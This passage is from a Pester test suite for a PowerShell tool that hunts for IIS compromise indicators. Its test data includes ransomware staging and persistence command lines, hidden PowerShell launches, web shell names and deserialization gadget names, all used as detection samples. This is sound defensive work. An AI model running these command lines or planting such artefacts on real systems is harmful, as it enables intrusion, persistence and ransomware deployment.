            $o.MaxMinutes | Should -Be 8
            $o.OutDir | Should -Be "C:\out 'x'"
            $o.Cwd | Should -Be $dir
        }
        It 'starts 64-bit PowerShell with the command as readable text, not encoded' {
            $call = $script:Ast250.Find({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.CommandElements[0].Extent.Text -eq '$ps64' }, $true)
            $call | Should -Not -BeNullOrEmpty
            $names = @($call.CommandElements | Where-Object { $_ -is [System.Management.Automation.Language.CommandParameterAst] } | ForEach-Object ParameterName)
            $names | Should -Contain 'Command'
            $names | Should -Not -Contain 'EncodedCommand'
        }
        It 'gives no command when a value holds a double quote or the command line would be too long' {
            # Windows PowerShell does not escape a double quote inside a native argument, and 32767 is the command-line limit.
            Get-RelaunchCommand 'C:\s.ps1' 'C:\' @{ ExcludeRule = @('NEM-"x') } | Should -BeNullOrEmpty
            Get-RelaunchCommand 'C:\s.ps1' 'C:\' @{ LogPath = @('C:\' + ('a' * 30000)) } | Should -BeNullOrEmpty
        }
    }

    Context '#23 -MaxMinutes' {
        AfterEach { $script:BudgetMs = 0; $script:BudgetSteps.Clear(); $script:BudgetCheckLines = 50000; $script:LogReadIssues.Clear() }
        It 'never runs out without a budget' {
            $script:BudgetMs = 0
            Test-OverBudget '7. Event logs' | Should -BeFalse
            Start-Step '7. Event logs' 6>$null | Should -BeTrue
            $script:BudgetSteps.Count | Should -Be 0
        }
        It 'skips a step once the budget is used up, and records it once' {
            $script:BudgetMs = 1; Start-Sleep -Milliseconds 5
            Start-Step '7. Event logs' 6>$null | Should -BeFalse
            Test-OverBudget '7. Event logs' | Should -BeTrue
            @($script:BudgetSteps) | Should -Be @('7. Event logs')
        }
        It 'reads no further log files once the budget is used up' {
            $dir = Join-Path $TestDrive 'budgetlogs'; New-Item -ItemType Directory -Path $dir -Force | Out-Null
            $hdr = "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port c-ip cs(User-Agent) sc-status sc-substatus sc-win32-status time-taken"
            foreach ($n in 'u_ex1.log', 'u_ex2.log') { Set-Content -LiteralPath (Join-Path $dir $n) -Value @($hdr, '2026-12-10 10:00:00 10.0.0.5 GET /a.aspx%u201c - 443 203.0.113.9 x 200 0 0 5') }
            $script:BudgetMs = 1; Start-Sleep -Milliseconds 5
            $Captured.Clear()
            [void](Invoke-IisLogScan -Files @(Get-ChildItem $dir) -Since ([datetime]'2026-12-08'))
            @($Captured | Where-Object { $_.Detail -match '203\.0\.113\.9' }).Count | Should -Be 0
            ($script:LogReadIssues -join ' ') | Should -Match '2 file\(s\) not read: the -MaxMinutes budget ran out'
            @($script:BudgetSteps) | Should -Contain '6. IIS and HTTPERR logs'
        }
        It 'stops part-way through a log file' {
            $p = Join-Path $TestDrive 'long.log'
            $lines = @('#Fields: date time c-ip cs-uri-stem sc-status') + (1..30 | ForEach-Object { "2026-12-10 10:00:00 203.0.113.9 /p$_ 200" })
            Set-Content -LiteralPath $p -Value $lines
            $script:BudgetCheckLines = 10; $script:BudgetMs = 1; Start-Sleep -Milliseconds 5
            $recs = @(ConvertFrom-W3CLogFile $p ([datetime]'2026-12-08'))
            $recs.Count | Should -BeLessThan 30
            ($script:LogReadIssues -join ' ') | Should -Match 'long\.log: stopped at line \d+: the -MaxMinutes budget ran out'
        }
        It 'turns skipped steps into coverage gaps for their own sources only' {
            $src = @('IIS W3C logs', 'HTTPERR logs', 'IIS exploit headers (X-Cmd, X-P)', 'Security 4688 process events', 'Temporary ASP.NET Files')
            $rows = @(Get-BudgetCoverageRows @('6. IIS and HTTPERR logs') $src)
            $rows.Source | Should -Contain 'Step 6. IIS and HTTPERR logs'
            $rows.Source | Should -Contain 'IIS W3C logs'
            $rows.Source | Should -Contain 'IIS exploit headers (X-Cmd, X-P)'
            $rows.Source | Should -Not -Contain 'Security 4688 process events'
            $rows.Source | Should -Not -Contain 'Temporary ASP.NET Files'
            ($rows | Where-Object Source -eq 'IIS W3C logs').Detail | Should -Match 'MaxMinutes'
        }
    }
}

Describe '2.5.0 version check' {
    It 'compares <Current> with the release tag <Tag>: <State>' -ForEach @(
        @{ Current = '2.5.0'; Tag = 'v2.6.0'; State = 'UpdateAvailable' }
        @{ Current = '2.5.0'; Tag = 'v2.10.0'; State = 'UpdateAvailable' }
        @{ Current = '2.5.0'; Tag = 'v2.5.0'; State = 'UpToDate' }
        @{ Current = '2.5.0'; Tag = '2.5.0'; State = 'UpToDate' }
        @{ Current = '2.5.0'; Tag = 'v2.4.1'; State = 'Newer' }
        @{ Current = '2.5.0'; Tag = 'latest'; State = 'Unknown' }
        @{ Current = '2.5.0'; Tag = 'v9.9.9; x'; State = 'Unknown' }
        @{ Current = '2.5.0'; Tag = ''; State = 'Unknown' }
    ) {
        Compare-HuntVersion $Current $Tag | Should -Be $State
    }
    It 'asks the GitHub releases API once, with a timeout and no more than a User-Agent and Accept header' {
        Mock Invoke-RestMethod { [pscustomobject]@{ tag_name = 'v2.6.0'; html_url = 'https://evil.example/' } }
        $r = Get-LatestRelease '2.5.0'
        $r.Tag | Should -Be 'v2.6.0'
        $r.Error | Should -BeNullOrEmpty
        Should -Invoke Invoke-RestMethod -Times 1 -Exactly -ParameterFilter {
            $Uri -eq 'https://api.github.com/repos/valystrum/Valystrum-NemesIIS-Hunt/releases/latest' -and $TimeoutSec -eq 10 -and
            $Headers['User-Agent'] -eq 'Valystrum-NemesIIS-Hunt/2.5.0' -and @($Headers.Keys).Count -eq 2 }
    }
    It 'returns the error instead of failing when GitHub cannot be reached' {
        Mock Invoke-RestMethod { throw 'The remote name could not be resolved' }
        $r = Get-LatestRelease '2.5.0'
        $r.Tag | Should -BeNullOrEmpty
        $r.Error | Should -Match 'could not be resolved'
    }
    It 'reports the result in words, with the fixed releases link and never one from the reply' {
        Mock Invoke-RestMethod { [pscustomobject]@{ tag_name = 'v2.6.0'; html_url = 'https://evil.example/' } }
        $c = Get-VersionCheck '2.5.0' (Get-LatestRelease '2.5.0')
        $c.State | Should -Be 'UpdateAvailable'
        $c.Latest | Should -Be '2.6.0'
        $c.Text | Should -Match '2\.6\.0 is available'
        $c.Text | Should -Match 'https://github\.com/valystrum/Valystrum-NemesIIS-Hunt/releases/latest'
        $c.Text | Should -Not -Match 'evil'
        (Get-VersionCheck '2.5.0' ([pscustomobject]@{ Tag = 'v2.5.0'; Error = '' })).Text | Should -Match 'latest release'
        $u = Get-VersionCheck '2.5.0' ([pscustomobject]@{ Tag = ''; Error = ('timed out ' * 60) })
        $u.State | Should -Be 'Unknown'
        $u.Latest | Should -BeNullOrEmpty
        $u.Text | Should -Match '^Could not check for a newer version'
        $u.Text.Length | Should -BeLessThan 300
    }
    It 'counts the age of the indicator lists in days' {
        Get-CatalogueAgeDays '2026-12-01' ([datetime]'2026-12-16 09:00') | Should -Be 15
        Get-CatalogueAgeDays '2026-12-16' ([datetime]'2026-12-16 23:59') | Should -Be 0
        Get-CatalogueAgeDays 'unknown' ([datetime]'2026-12-16') | Should -Be -1
    }
    It 'calls indicator lists of <Age> days stale: <Stale> (version check: <State>)' -ForEach @(
        @{ Age = 15; State = ''; Stale = $true }
        @{ Age = 14; State = ''; Stale = $false }
        @{ Age = 30; State = 'Unknown'; Stale = $true }
        @{ Age = 30; State = 'UpdateAvailable'; Stale = $true }
        @{ Age = 30; State = 'UpToDate'; Stale = $false }
        @{ Age = 30; State = 'Newer'; Stale = $false }
        @{ Age = -1; State = ''; Stale = $false }
    ) {
        Test-CatalogueStale $Age $State | Should -Be $Stale
    }
    It 'adds latestVersion to the summary, after version' {
        $run = New-RunInfo -Version '2.5.0' -RunId 'r' -Start ([datetime]'2026-12-12') -End ([datetime]'2026-12-12') -Since ([datetime]'2026-12-08') -CatalogueAsOf '2026-12-12'
        $c = [pscustomobject]@{ High = 0; Medium = 0; Exposure = 0 }
        $s = Get-RunSummary -Counts $c -Gaps @() -Partial $false -Excluded @() -Run $run -Report 'r.csv' -LatestVersion '2.6.0'
        @($s.Keys) | Should -Be @('verdict', 'exitCode', 'high', 'medium', 'exposure', 'gaps', 'partial', 'attempts', 'attemptsOnly', 'outcomeUnknown', 'mode', 'excludedRules', 'host', 'version', 'latestVersion', 'runId', 'report')
        $s.latestVersion | Should -Be '2.6.0'
        (Get-RunSummary -Counts $c -Gaps @() -Partial $false -Excluded @() -Run $run -Report 'r.csv').latestVersion | Should -BeNullOrEmpty
        ConvertTo-SummaryLine $s | Should -Match '"version":"2\.5\.0","latestVersion":"2\.6\.0","runId"'
    }
    It 'makes its only network call in Get-LatestRelease, and calls that only under -CheckUpdate' {
        $ast = [System.Management.Automation.Language.Parser]::ParseFile($ScriptPath, [ref]$null, [ref]$null)
        $netCmd = 'Invoke-RestMethod', 'Invoke-WebRequest', 'Start-BitsTransfer', 'Test-NetConnection', 'Resolve-DnsName', 'Send-MailMessage'
        $calls = @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.GetCommandName() -in $netCmd }, $true))
        $calls.Count | Should -Be 1
        $fn = $calls[0].Parent; while ($fn -and $fn -isnot [System.Management.Automation.Language.FunctionDefinitionAst]) { $fn = $fn.Parent }
        $fn.Name | Should -Be 'Get-LatestRelease'
        $types = @($ast.FindAll({ param($n) ($n -is [System.Management.Automation.Language.TypeExpressionAst] -or $n -is [System.Management.Automation.Language.TypeConstraintAst]) -and $n.TypeName.FullName -match 'WebClient|HttpClient|TcpClient|UdpClient|WebRequest|Sockets' }, $true))
        $types.Count | Should -Be 0
        $newObj = @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.GetCommandName() -eq 'New-Object' -and $n.Extent.Text -match 'WebClient|HttpClient|TcpClient|UdpClient|WebRequest|Sockets' }, $true))
        $newObj.Count | Should -Be 0
        $uses = @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.GetCommandName() -eq 'Get-LatestRelease' }, $true))
        $uses.Count | Should -Be 1
        $if = $uses[0].Parent; while ($if -and $if -isnot [System.Management.Automation.Language.IfStatementAst]) { $if = $if.Parent }
        $if.Clauses[0].Item1.Extent.Text | Should -Be '$CheckUpdate'
    }
}


Describe '2.6.0 Remediations exit code' {
    BeforeAll {
        $ast = [System.Management.Automation.Language.Parser]::ParseFile($ScriptPath, [ref]$null, [ref]$null)
        $f = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Get-RelaunchCommand' }, $true)
        . ([scriptblock]::Create($f.Extent.Text))
    }
    It 'turns hunt code <Code> into <Want> under -RemediationsExitCode, and keeps it otherwise' -ForEach @(
        @{ Code = 0; Want = 0 }, @{ Code = 1; Want = 1 }, @{ Code = 2; Want = 1 }, @{ Code = 3; Want = 1 }, @{ Code = 4; Want = 1 }
    ) {
        Get-ProcessExitCode $Code $true | Should -Be $Want
        Get-ProcessExitCode $Code $false | Should -Be $Code
    }
    It 'passes the exit code of the 64-bit run on under -RemediationsExitCode' {
        $c = Get-RelaunchCommand 'C:\s.ps1' 'C:\' ([ordered]@{ RemediationsExitCode = [switch]$true; SummaryOnly = [switch]$true })
        $c | Should -Match '-RemediationsExitCode:\$true -SummaryOnly:\$true; exit \$LASTEXITCODE$'
    }
}

Describe '2.7.0 community detection packs' {
    Context '#1 ysoserial.net gadget types in ASP.NET events (Salehswt)' {
        It 'names the gadget in <Case>' -ForEach @(
            @{ Case = 'a cast error after deserialization'; Want = 'TextFormattingRunProperties'
               Msg = "Event code: 3005`r`nException type: InvalidCastException`r`nException message: Unable to cast object of type 'Microsoft.VisualStudio.Text.Formatting.TextFormattingRunProperties' to type 'System.Web.UI.Pair'." }
            @{ Case = 'the surrogate selector'; Want = 'ActivitySurrogateSelector'
               Msg = 'Exception message: Type System.Workflow.ComponentModel.Serialization.ActivitySurrogateSelector+ObjectSurrogate+ObjectSerializedRef is not marked as serializable.' }
            @{ Case = 'ObjectDataProvider next to LosFormatter'; Want = 'ObjectDataProvider'
               Msg = 'at System.Web.UI.LosFormatter.Deserialize(String input) ... System.Windows.Data.ObjectDataProvider' }
        ) {
            Get-GadgetName $Msg | Should -Be $Want
        }
        It 'leaves <Case> alone' -ForEach @(
            @{ Case = 'ObjectDataProvider without ViewState'; Msg = 'System.Windows.Data.ObjectDataProvider failed to bind' }
            @{ Case = 'an ordinary ViewState failure'; Msg = 'Event code: 4009 Viewstate verification failed. Reason: The viewstate supplied failed integrity check.' }
            @{ Case = 'an ordinary application error'; Msg = 'Exception type: NullReferenceException at Shop.Default.Page_Load' }
        ) {
            Get-GadgetName $Msg | Should -BeNullOrEmpty
        }
    }

    Context '#2 Defender detections in the web server, and the Defender event log (ubais7)' {
        It 'rates an unnamed detection High in <Case>' -ForEach @(
            @{ Case = 'a web root'; Proc = ''; Res = @('file:_C:\inetpub\wwwroot\shop\upload.aspx') }
            @{ Case = 'the compile cache'; Proc = 'Unknown'; Res = @('file:_C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\1a\2b\App_Web_x.dll') }
            @{ Case = 'the worker process'; Proc = 'C:\Windows\System32\inetsrv\w3wp.exe'; Res = @('file:_C:\Windows\Temp\x.exe') }
        ) {
            $r = Get-DefenderRating 'Trojan:Win32/Wacatac.B!ml' $Proc $Res
            $r.Sev | Should -Be 'High'
            $r.Label | Should -Match 'web server'
        }
        It 'keeps a detection Medium without a label when <Case>' -ForEach @(
            @{ Case = 'the file is elsewhere'; Proc = ''; Res = @('file:_C:\Users\Public\Downloads\tool.exe') }
            @{ Case = 'only a command line names a web folder or w3wp.exe'; Proc = 'C:\Program Files\Git\bin\bash.exe'
               Res = @('CmdLine:_C:\Program Files\Git\bin\bash.exe -c grep -r w3wp.exe C:\inetpub\wwwroot\ ; dir file:_C:\inetpub\x') }
        ) {
            $r = Get-DefenderRating 'Trojan:Win32/Wacatac.B!ml' $Proc $Res
            $r.Sev | Should -Be 'Medium'
            $r.Label | Should -BeNullOrEmpty
        }
        It 'keeps the rating of a name Microsoft gave: <Name>' -ForEach @(
            @{ Name = 'Exploit:Win32/IISMemLeak.BT'; Sev = 'Medium' }
            @{ Name = 'Exploit:Script/IISNemes.A!gen'; Sev = 'High' }
        ) {
            (Get-DefenderRating $Name 'C:\Windows\System32\inetsrv\w3wp.exe' @()).Sev | Should -Be $Sev
        }
        It 'turns Defender events 1116 and 1117 into one row per detection' {
            $ev = @(
                [pscustomobject]@{ Id = 1116; Time = [datetime]'2026-12-10T08:00:00'; Data = @{ 'Detection ID' = '{A}'; 'Threat Name' = 'Exploit:Script/IISNemes.A!gen'; 'Path' = 'file:_C:\inetpub\wwwroot\x.aspx'; 'Process Name' = 'C:\Windows\System32\inetsrv\w3wp.exe' } }
                [pscustomobject]@{ Id = 1117; Time = [datetime]'2026-12-10T08:00:02'; Data = @{ 'Detection ID' = '{A}'; 'Threat Name' = 'Exploit:Script/IISNemes.A!gen'; 'Action Name' = 'Quarantine' } }
                [pscustomobject]@{ Id = 1116; Time = [datetime]'2026-12-10T09:00:00'; Data = @{ 'Detection ID' = '{B}'; 'Threat Name' = 'Trojan:Win32/Wacatac.B!ml'; 'Path' = 'file:_C:\Users\Public\a.exe'; 'Process Name' = 'Unknown' } }
            )
            $r = @(ConvertFrom-DefenderEvents $ev)
            $r.Count | Should -Be 2
            $r[0].Name | Should -Be 'Exploit:Script/IISNemes.A!gen'
            $r[0].Acted | Should -BeTrue
            $r[0].Process | Should -Match 'w3wp'
            $r[1].Acted | Should -BeFalse
            $r[1].Resources | Should -Be 'file:_C:\Users\Public\a.exe'
            $r[1].Process | Should -BeNullOrEmpty
        }
        It 'splits the Path of a Defender event into its resources' {
            $ev = [pscustomobject]@{ Id = 1116; Time = [datetime]'2026-12-10T08:00:00'; Data = @{ 'Detection ID' = '{C}'; 'Threat Name' = 'X'; 'Path' = 'file:_C:\inetpub\wwwroot\a.aspx; process:_pid:4321,ProcessStart:1' } }
            @((ConvertFrom-DefenderEvents @($ev))[0].Resources) | Should -Be @('file:_C:\inetpub\wwwroot\a.aspx', 'process:_pid:4321,ProcessStart:1')
        }
    }

    Context '#3 app pools that run as LocalSystem (ubais7)' {
        It 'lists the pools that run as LocalSystem: <Case>' -ForEach @(
            @{ Case = 'own identity'; Def = 'ApplicationPoolIdentity'; Want = @('Legacy') }
            @{ Case = 'inherited from applicationPoolDefaults'; Def = 'LocalSystem'; Want = @('Legacy', 'Shop') }
        ) {
            $x = [xml]@"
<configuration><system.applicationHost><applicationPools>
  <add name="Legacy"><processModel identityType="LocalSystem" /></add>
  <add name="Shop" />
  <add name="Api"><processModel identityType="ApplicationPoolIdentity" /></add>
  <add name="Svc"><processModel identityType="SpecificUser" userName="svc_web" /></add>
  <applicationPoolDefaults><processModel identityType="$Def" /></applicationPoolDefaults>
</applicationPools></system.applicationHost></configuration>
"@
            @(Get-LocalSystemPools $x) | Should -Be $Want
        }
        It 'lists nothing when no pool runs as LocalSystem' {
            @(Get-LocalSystemPools ([xml]'<configuration><applicationPools><add name="Shop" /></applicationPools></configuration>')).Count | Should -Be 0
        }
    }

    Context '#4 PoC markers from the community packs (Medium)' {
        It 'finds <Marker> in a compiled file (<Enc>)' -ForEach @(
            @{ Marker = '@NEM@'; Enc = 'ASCII' }
            @{ Marker = '__nem_'; Enc = 'Unicode' }
            @{ Marker = 'NEMESISEND'; Enc = 'UTF8' }
        ) {
            Test-CommunityMarkerBytes ([Text.Encoding]::$Enc.GetBytes("x = `"$($Marker)9F3A`"")) | Should -Be $Marker
        }
        It 'leaves ordinary compiled code alone' {
            Test-CommunityMarkerBytes ([Text.Encoding]::Unicode.GetBytes('Public Class Default_aspx : Inherits Page')) | Should -BeNullOrEmpty
        }
        It 'reports a marker in a logged request as Medium: <Hit> for <Line>' -ForEach @(
            @{ Line = '2026-12-11 10:00:00 10.0.0.5 GET /default.aspx q=%40NEM%40 443 - 1.2.3.4 - 500'; Hit = $true }
            @{ Line = '2026-12-11 10:00:00 10.0.0.5 GET /a.aspx c=echo+NEMESISEND9F3A 443 - 1.2.3.4 - 500'; Hit = $true }
            @{ Line = '2026-12-11 10:00:00 10.0.0.5 GET /mail/compose.aspx to=anne@nemo.example 443 - 1.2.3.4 - 200'; Hit = $false }
        ) {
            $p = $LogPatterns['PoC marker from a community pack']
            $p.Sev | Should -Be 'Medium'
            $Line -match $p.Rx | Should -Be $Hit
        }
    }

    Context '#5 X-Forwarded-For behind a load balancer (merabytes, ubais7)' {
        It 'takes the client <Want> from <Xff> when c-ip is <Cip>' -ForEach @(
            @{ Cip = '10.0.0.4'; Xff = '203.0.113.5'; Want = '203.0.113.5' }
            @{ Cip = '10.0.0.4'; Xff = '198.51.100.9,+203.0.113.5'; Want = '203.0.113.5' }
            @{ Cip = '172.16.0.9'; Xff = '203.0.113.5,+10.1.1.1'; Want = '203.0.113.5' }
            @{ Cip = '10.0.0.4'; Xff = '203.0.113.5:51234'; Want = '203.0.113.5' }
            @{ Cip = '192.168.1.2'; Xff = '[2001:db8::5]:443'; Want = '2001:db8::5' }
            @{ Cip = '10.0.0.4'; Xff = '10.1.1.5'; Want = '10.1.1.5' }
        ) {
            Get-ForwardedClient $Cip $Xff | Should -Be $Want
        }
        It 'keeps c-ip when <Case>' -ForEach @(
            @{ Case = 'c-ip is public (anyone can send the header)'; Cip = '198.51.100.7'; Xff = '203.0.113.5' }
            @{ Case = 'the header holds no address'; Cip = '10.0.0.4'; Xff = 'unknown' }
            @{ Case = 'the header is empty'; Cip = '10.0.0.4'; Xff = '' }
        ) {
            Get-ForwardedClient $Cip $Xff | Should -BeNullOrEmpty
        }
        It 'reads the client from a logged X-Forwarded-For field and keeps the proxy' {
            $p = Join-Path $TestDrive 'u_ex261210.log'
            @(
                '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port c-ip sc-status X-Forwarded-For'
                '2026-12-10 10:00:01 10.0.0.5 GET /default.aspx - 443 10.0.0.4 200 38.107.226.234'
                '2026-12-10 10:00:02 10.0.0.5 GET /index.html - 443 10.0.0.4 200 -'
            ) | Set-Content -LiteralPath $p
            $r = @(ConvertFrom-W3CLogFile $p)
            $r[0].ClientIp | Should -Be '38.107.226.234'
            $r[0].ProxyIp | Should -Be '10.0.0.4'
            $r[1].ClientIp | Should -Be '10.0.0.4'
            $r[1].ProxyIp | Should -BeNullOrEmpty
        }
        It 'names the client and the proxy in the attacker-IP summary' {
            $d = Join-Path $TestDrive 'xff'; New-Item -ItemType Directory $d | Out-Null
            @(
                '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port c-ip sc-status sc-bytes cs(X-Forwarded-For)'
                '2026-12-10 10:00:01 10.0.0.5 GET /default.aspx - 443 10.0.0.4 200 100 38.107.226.234'
            ) | Set-Content -LiteralPath (Join-Path $d 'u_ex261210.log')
            $Captured.Clear()
            Invoke-IisLogScan -Files @(Get-ChildItem -LiteralPath $d -File) -Since ([datetime]'2026-01-01') -Staged @() | Out-Null
            $s = @($Captured | Where-Object Check -eq 'Attacker-IP / exploit requests in IIS logs')
            $s.Count | Should -Be 1
            $s[0].Extra.SourceIP | Should -Be '38.107.226.234'
            $s[0].Detail | Should -Match 'proxy 10\.0\.0\.4'
        }
    }
}

Describe '2.8.0 source refresh' {
    Context 'Sorry ransomware through NemesIIS (Huntress, Unit 42)' {
        It 'rates w3wp.exe starting MSBuild.exe as High' {
            Get-WebChildSeverity 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe' 'MSBuild.exe /nologo x.proj' | Should -Be 'High'
        }
        It 'finds the Sorry staging in a command line: <Text>' -ForEach @(
            @{ Text = '"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe" /nologo /v:q /nr:false /m:1 "C:\ProgramData\DeviceHealth_4fa56c1087\project.xml"' }
            @{ Text = 'schtasks.exe /Create /XML C:\ProgramData\DeviceHealth_4fa56c1087\task.xml /TN \Microsoft\Windows\DeviceHealth\D4fa56c1087' }
            @{ Text = 'type C:\Windows\SystemTemp\nemesis_url\main_4412.txt' }
            @{ Text = '$a = [Reflection.Assembly]::Load($b) # FileEncryptor20' }
        ) {
            Test-CmdIoc $Text | Should -BeTrue
        }
        It 'leaves an ordinary build and a plain DeviceHealth folder alone: <Text>' -ForEach @(
            @{ Text = 'MSBuild.exe /nologo /v:q C:\src\Shop\Shop.sln /p:Configuration=Release' }
            @{ Text = 'dir C:\ProgramData\DeviceHealth_backup' }
        ) {
            Test-CmdIoc $Text | Should -BeFalse
        }
        It 'recognises the .tmpac temporary file: <Name> is <Hit>' -ForEach @(
            @{ Name = 'web.config.tmpac'; Hit = $true }
            @{ Name = 'orders.mdf.tmpab'; Hit = $true }
            @{ Name = 'notes.tmpacx'; Hit = $false }
        ) {
            $Name -match $RansomExtRx | Should -Be $Hit
        }
        It 'names the staging record in Temp: <Name> is <Hit>' -ForEach @(
            @{ Name = 'nemesis_url-main_4412.txt'; Hit = $true }
            @{ Name = 'nemesis_url-main_.txt'; Hit = $false }
        ) {
            $Name -match $TempNameRegex | Should -Be $Hit
        }
        It 'rates the task <Name> as <Sev>' -ForEach @(
            @{ Name = '\Microsoft\Windows\DeviceHealth\D4fa56c1087'; Sev = 'High' }
            @{ Name = '\Microsoft\Windows\DeviceHealth\DA1B2C3D4E5'; Sev = 'High' }
            @{ Name = '\WinComponent'; Sev = 'High' }
            @{ Name = '\c2pytmp'; Sev = 'High' }
            @{ Name = 'c2sys'; Sev = 'High' }
            @{ Name = '\Microsoft\Network\svcn'; Sev = 'Medium' }
        ) {
            Get-IocTaskSeverity $Name | Should -Be $Sev
        }
        It 'leaves the task <Name> alone' -ForEach @(
            @{ Name = 'D4fa56c1087' }
            @{ Name = '\Microsoft\Windows\DeviceHealth\HealthCheck' }
            @{ Name = '\svcn' }
            @{ Name = '\Microsoft\Network\svcnet' }
        ) {
            Get-IocTaskSeverity $Name | Should -BeNullOrEmpty
        }
        It 'reads the X-ATOUXL loader header when the site logs it' {
            foreach ($h in 'x-atouxl', 'cs(x-atouxl)') { $ImplantHeaderFields | Should -Contain $h }
        }
    }

    Context 'files and folders with a random part in the name' {
        It 'rates <Path> as <Sev>' -ForEach @(
            @{ Path = 'C:\ProgramData\DeviceHealth_4fa56c1087'; Sev = 'High' }
            @{ Path = 'C:\ProgramData\DeviceHealth_4fa56c1087\payload.dat'; Sev = 'High' }
            @{ Path = 'C:\ProgramData\DeviceHealth_marker_4fa56c1087.txt'; Sev = 'High' }
            @{ Path = 'C:\Windows\SystemTemp\nemesis_url'; Sev = 'High' }
            @{ Path = 'C:\Windows\SystemTemp\nemesis_url\main_4412.txt'; Sev = 'High' }
            @{ Path = 'C:\Windows\Temp\H_a1b2c3'; Sev = 'Medium' }
            @{ Path = 'C:\ProgramData\Microsoft\Windows\Caches\9f2c7a1e4b6d48c0a3e5f7b9d1c3e5a7\pythonw.exe'; Sev = 'Medium' }
            @{ Path = 'C:\ProgramData\svcd\svcd.exe'; Sev = 'Medium' }
            @{ Path = 'C:\ProgramData\svcnet.exe'; Sev = 'Medium' }
        ) {
            $r = Get-DropArtifact $Path
            $r.Sev | Should -Be $Sev
            $r.Note | Should -Not -BeNullOrEmpty
        }
        It 'leaves <Path> alone' -ForEach @(
            @{ Path = 'C:\ProgramData\DeviceHealth_backup' }
            @{ Path = 'C:\Windows\Temp\H_report.txt' }
            @{ Path = 'C:\Windows\Temp\H_a1b2c3d4' }
            @{ Path = 'C:\ProgramData\Microsoft\Windows\Caches\cversions.2.db' }
            @{ Path = 'C:\Python311\pythonw.exe' }
            @{ Path = 'C:\ProgramData\svcd\config.json' }
        ) {
            Get-DropArtifact $Path | Should -BeNullOrEmpty
        }
    }

    Context 'c2py and the NemesIIS-VBS stager (Symantec), HoneyLabs markers' {
        It 'finds <Text>' -ForEach @(
            @{ Text = 'powershell -NoProfile -WindowStyle Hidden -File C:\Windows\Temp\b.ps1 -Detachneng' }
            @{ Text = 'powershell -ep bypass -File C:\Users\x\AppData\Local\Temp\c2py_install\phantom.ps1' }
            @{ Text = 'cmd.exe /c echo NEMESIS_OK' }
        ) {
            Test-CmdIoc $Text | Should -BeTrue
        }
        It 'leaves <Text> alone' -ForEach @(
            @{ Text = 'powershell -File C:\Scripts\sync.ps1 -Detach' }
            @{ Text = 'cmd.exe /c echo OK' }
        ) {
            Test-CmdIoc $Text | Should -BeFalse
        }
        It 'names the chunk file <Name> in Temp: <Hit>' -ForEach @(
            @{ Name = 'cve.exe_0.b64'; Hit = $true }
            @{ Name = 'GodPotato.exe_12.b64'; Hit = $true }
            @{ Name = 'svchost.exe_2.b64'; Hit = $true }
            @{ Name = 'lib_Ab12Cd.b64'; Hit = $true }
            @{ Name = 'report_1.b64'; Hit = $false }
            @{ Name = 'cve.exe_x.b64'; Hit = $false }
            @{ Name = 'lib.b64'; Hit = $false }
        ) {
            $Name -match $TempNameRegex | Should -Be $Hit
        }
    }

    Context 'web shells and IIS configuration (Field Effect, HoneyLabs, SOCRadar)' {
        It 'rates the shell name <Name> as single-vendor (Medium): <Hit>' -ForEach @(
            @{ Name = 'ant.aspx'; Hit = $true }
            @{ Name = 'lib_Xk29fQ.aspx'; Hit = $true }
            @{ Name = 'default_ojps.ashx'; Hit = $true }
            @{ Name = 'default_jsbg.ashx'; Hit = $true }
            @{ Name = 'shell.q7x'; Hit = $true }
            @{ Name = 'default.aspx'; Hit = $false }
            @{ Name = 'library.aspx'; Hit = $false }
            @{ Name = 'lib_.aspx'; Hit = $false }
            @{ Name = 'default_ab.ashx'; Hit = $false }
            @{ Name = 'default_page.aspx'; Hit = $false }
        ) {
            $Name -match $ReportedShellNameRx | Should -Be $Hit
        }
        It 'reports a request for a single-vendor shell name as Medium: <Path> is <Hit>' -ForEach @(
            @{ Path = '/ant.aspx'; Hit = $true }
            @{ Path = '/lib_Xk29fQ.aspx'; Hit = $true }
            @{ Path = '/default_ojps.ashx'; Hit = $true }
            @{ Path = '/app/x.q7x'; Hit = $true }
            @{ Path = '/library.aspx'; Hit = $false }
        ) {
            $p = $LogPatterns['Reported web shell request (single vendor)']
            $p.Sev | Should -Be 'Medium'
            "2026-12-12 10:00:00 10.0.0.5 GET $Path - 443 - 1.2.3.4 - 200" -match $p.Rx | Should -Be $Hit
        }
        It 'reports the FmMod module once, as Medium (<Case>)' -ForEach @(
            @{ Case = 'managed'; Add = '<add name="FmMod" type="FmMod.Module, FmMod" />' }
            @{ Case = 'by type'; Add = '<add name="Helper" type="Web.FmMod, Web" />' }
        ) {
            $r = @(Get-IisConfigTampering "<configuration><system.webServer><modules>$Add</modules></system.webServer></configuration>" $false)
            $r.Count | Should -Be 1
            $r[0].Check | Should -Be 'IIS module FmMod (SOCRadar)'
            $r[0].Severity | Should -Be 'Medium'
        }
        It 'reports an extension mapped to ASP.NET pages (<Case>)' -ForEach @(
            @{ Case = 'IIS handler'; Cfg = '<system.webServer><handlers><add name="q7x" path="*.q7x" verb="*" type="System.Web.UI.PageHandlerFactory" /></handlers></system.webServer>' }
            @{ Case = 'classic handler'; Cfg = '<system.web><httpHandlers><add path="*.q7x" verb="*" type="System.Web.UI.PageHandlerFactory" /></httpHandlers></system.web>' }
            @{ Case = 'build provider'; Cfg = '<system.web><compilation><buildProviders><add extension=".q7x" type="System.Web.Compilation.PageBuildProvider" /></buildProviders></compilation></system.web>' }
        ) {
            $r = @(Get-IisConfigTampering "<configuration>$Cfg</configuration>" $false)
            $r.Count | Should -Be 1
            $r[0].Check | Should -Be 'Extension mapped to ASP.NET pages'
            $r[0].Severity | Should -Be 'Medium'
            $r[0].Detail | Should -BeLike '*q7x*'
        }
        It 'leaves the standard .aspx page mapping alone' {
